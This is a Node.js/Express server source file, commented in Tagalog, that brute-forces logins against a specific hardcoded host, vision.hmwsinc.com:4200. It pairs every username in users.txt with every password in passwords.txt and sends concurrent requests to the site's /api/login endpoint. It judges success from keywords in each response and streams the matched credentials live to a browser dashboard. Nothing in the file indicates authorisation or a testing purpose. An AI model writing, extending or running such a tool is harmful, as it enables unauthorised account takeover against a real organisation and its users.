import fs from 'node:fs/promises';
import http from 'node:http';
import https from 'node:https';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import express from 'express';
import axios from 'axios';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const PORT = process.env.PORT || 3000;

const TARGET_ORIGIN = 'https://vision.hmwsinc.com:4200';
const USERS_PATH = path.join(__dirname, 'users.txt');
const PASSWORDS_PATH = path.join(__dirname, 'passwords.txt');

const CONCURRENCY_LIMIT = 6;
const BATCH_DELAY_MS = 50;

const httpClient = axios.create({
  baseURL: TARGET_ORIGIN,
  timeout: 8000,
  httpAgent: new http.Agent({ keepAlive: true, maxSockets: CONCURRENCY_LIMIT }),
  httpsAgent: new https.Agent({ keepAlive: true, maxSockets: CONCURRENCY_LIMIT }),
  headers: {
    Accept: 'application/json, text/plain, */*',
    'X-Requested-With': 'XMLHttpRequest',
  },
});

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

function parseTextRows(rawText) {
  return rawText
    .split(/\r?\n/)
    .map((entry) => entry.trim())
    .filter((entry) => entry.length > 0);
}

async function loadCredentialsFromFiles() {
  const [usersRaw, passwordsRaw] = await Promise.all([
    fs.readFile(USERS_PATH, 'utf8'),
    fs.readFile(PASSWORDS_PATH, 'utf8'),
  ]);

  return {
    users: parseTextRows(usersRaw),
    passwords: parseTextRows(passwordsRaw),
  };
}

function buildCookieString(responseHeaders) {
  const setCookieList = responseHeaders?.['set-cookie'];
  if (!Array.isArray(setCookieList) || setCookieList.length === 0) {
    return '';
  }

  return setCookieList
    .map((cookieEntry) => cookieEntry.split(';')[0]?.trim())
    .filter(Boolean)
    .join('; ');
}

function evaluateLoginResult(payload, httpStatus) {
  if (httpStatus < 200 || httpStatus >= 300) {
    return false;
  }

  if (typeof payload === 'boolean') {
    return payload;
  }

  if (typeof payload === 'string') {
    const normalized = payload.toLowerCase();
    const hasFailureWord = [
      'invalid',
      'fail',
      'failed',
      'incorrect',
      'error',
      'unauthorized',
      'denied',
    ].some((word) => normalized.includes(word));

    if (hasFailureWord) {
      return false;
    }

    return ['success', 'ok', 'authenticated', 'logged in', 'welcome'].some((word) =>
      normalized.includes(word)
    );
  }

  if (payload && typeof payload === 'object') {
    if (
      payload.success === false ||
      payload.ok === false ||
      payload.authenticated === false ||
      payload.loggedIn === false ||
      Boolean(payload.error)
    ) {
      return false;
    }

    if (
      payload.success === true ||
      payload.ok === true ||
      payload.authenticated === true ||
      payload.loggedIn === true ||
      Boolean(payload.token)
    ) {
      return true;
    }
  }

  return true;
}

async function requestLogin(username, password) {
  const response = await httpClient.get('/api/login', {
    params: {
      user: username,
      pass: password,
      _t: Date.now(),
    },
    headers: {
      'Content-Type': 'application/json',
      Accept: 'application/json',
      'Cache-Control': 'no-cache',
    },
  });

  return {
    status: response.status,
    data: response.data,
    cookieString: buildCookieString(response.headers),
  };
}

async function fetchRootHtml(cookieString) {
  await httpClient.get('/', {
    params: { _t: Date.now() },
    responseType: 'text',
    headers: {
      Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
      ...(cookieString ? { Cookie: cookieString } : {}),
    },
  });
}

function sleep(ms) {
  return new Promise((resolve) => setTimeout(resolve, ms));
}

function sendSseEvent(res, eventName, data) {
  if (res.writableEnded) return;
  res.write(`event: ${eventName}\n`);
  res.write(`data: ${JSON.stringify(data)}\n\n`);
}

// Sinusubukan ang lahat ng passwords para sa ISANG username nang may live progress callback
async function testAllPasswordsForUser(
  username,
  userIndex,
  totalUsers,
  passwords,
  concurrency = CONCURRENCY_LIMIT,
  onProgress = () => {}
) {
  let cursor = 0;
  let successCount = 0;
  let failedCount = 0;
  const matchedList = [];

  async function worker() {
    while (true) {
      const currentIndex = cursor++;
      if (currentIndex >= passwords.length) {
        break;
      }

      const passwordLine = currentIndex + 1; // 1-based line number sa passwords.txt
      const candidatePassword = passwords[currentIndex];

      onProgress({
        type: 'attempt',
        username,
        userIndex: userIndex + 1,
        totalUsers,
        passwordLine,
        totalPasswords: passwords.length,
        password: candidatePassword,
      });

      try {
        const loginResult = await requestLogin(username, candidatePassword);
        const isValid = evaluateLoginResult(loginResult.data, loginResult.status);

        if (isValid) {
          await fetchRootHtml(loginResult.cookieString).catch(() => {});
          successCount += 1;
          const hit = {
            username,
            password: candidatePassword,
            passwordLine,
          };
          matchedList.push(hit);

          onProgress({
            type: 'hit',
            hit,
            successCount,
            failedCount,
          });
        } else {
          failedCount += 1;
        }
      } catch (err) {
        console.error(
          `[${username}] Error on password line #${passwordLine}:`,
          err.message
        );
        failedCount += 1;
      }

      onProgress({
        type: 'tick',
        username,
        userIndex: userIndex + 1,
        totalUsers,
        passwordLine,
        totalPasswords: passwords.length,
        successCount,
        failedCount,
      });

      if (BATCH_DELAY_MS > 0) {
        await sleep(BATCH_DELAY_MS);
      }
    }
  }

  const workers = Array.from(
    { length: Math.min(concurrency, passwords.length) },
    () => worker()
  );

  await Promise.all(workers);

  return { successCount, failedCount, matchedList };
}

// Live SSE endpoint para makita sa UI ang bawat linya ng passwords.txt habang tumatakbo
app.get('/api/stream-login', async (req, res) => {
  res.setHeader('Content-Type', 'text/event-stream; charset=utf-8');
  res.setHeader('Cache-Control', 'no-cache, no-transform');
  res.setHeader('Connection', 'keep-alive');
  res.flushHeaders?.();

  let clientClosed = false;
  req.on('close', () => {
    clientClosed = true;
  });

  let users = [];
  let passwords = [];

  try {
    ({ users, passwords } = await loadCredentialsFromFiles());
  } catch {
    sendSseEvent(res, 'error', {
      error: 'Hindi mabasa ang users.txt o passwords.txt.',
    });
    return res.end();
  }

  if (users.length === 0 || passwords.length === 0) {
    sendSseEvent(res, 'error', {
      error: 'Walang laman ang users.txt o passwords.txt.',
    });
    return res.end();
  }

  let totalSuccess = 0;
  let totalFailed = 0;
  const allMatched = [];

  sendSseEvent(res, 'start', {
    totalUsers: users.length,
    totalPasswords: passwords.length,
  });

  for (let uIdx = 0; uIdx < users.length; uIdx++) {
    if (clientClosed) break;

    const username = users[uIdx];
    sendSseEvent(res, 'user-start', {
      username,
      userIndex: uIdx + 1,
      totalUsers: users.length,
      totalPasswords: passwords.length,
    });

    const result = await testAllPasswordsForUser(
      username,
      uIdx,
      users.length,
      passwords,
      CONCURRENCY_LIMIT,
      (ev) => {
        if (clientClosed) return;
        if (ev.type === 'attempt') {
          sendSseEvent(res, 'attempt', ev);
        } else if (ev.type === 'hit') {
          totalSuccess += 1;
          allMatched.push(ev.hit);
          sendSseEvent(res, 'hit', {
            hit: ev.hit,
            totalSuccess,
            totalFailed,
          });
        } else if (ev.type === 'tick') {
          // Binibilang nang live sa outer loop
        }
      }
    );

    totalFailed += result.failedCount;
    sendSseEvent(res, 'counts', {
      totalSuccess,
      totalFailed,
    });
  }

  sendSseEvent(res, 'done', {
    totalSuccess,
    totalFailed,
    matchedList: allMatched,
  });
  res.end();
});

app.post('/api/trigger-login', async (req, res) => {
  let users = [];
  let passwords = [];

  try {
    ({ users, passwords } = await loadCredentialsFromFiles());
  } catch {
    return res.status(500).json({
      successCount: 0,
      failedCount: 0,
      matchedList: [],
      error: 'Hindi mabasa ang users.txt o passwords.txt.',
    });
  }

  if (users.length === 0 || passwords.length === 0) {
    return res.status(400).json({
      successCount: 0,
      failedCount: 0,
      matchedList: [],
      error: 'Walang laman ang users.txt o passwords.txt.',
    });
  }

  let totalSuccess = 0;
  let totalFailed = 0;
  const allMatched = [];

  for (let uIdx = 0; uIdx < users.length; uIdx++) {
    const username = users[uIdx];
    const result = await testAllPasswordsForUser(
      username,
      uIdx,
      users.length,
      passwords,
      CONCURRENCY_LIMIT
    );
    totalSuccess += result.successCount;
    totalFailed += result.failedCount;
    allMatched.push(...result.matchedList);
  }

  return res.json({
    usersProcessed: users.length,
    passwordsPerUser: passwords.length,
    successCount: totalSuccess,
    failedCount: totalFailed,
    matchedList: allMatched,
  });
});

app.listen(PORT, () => {
  console.log('Server running on port ' + PORT);
});
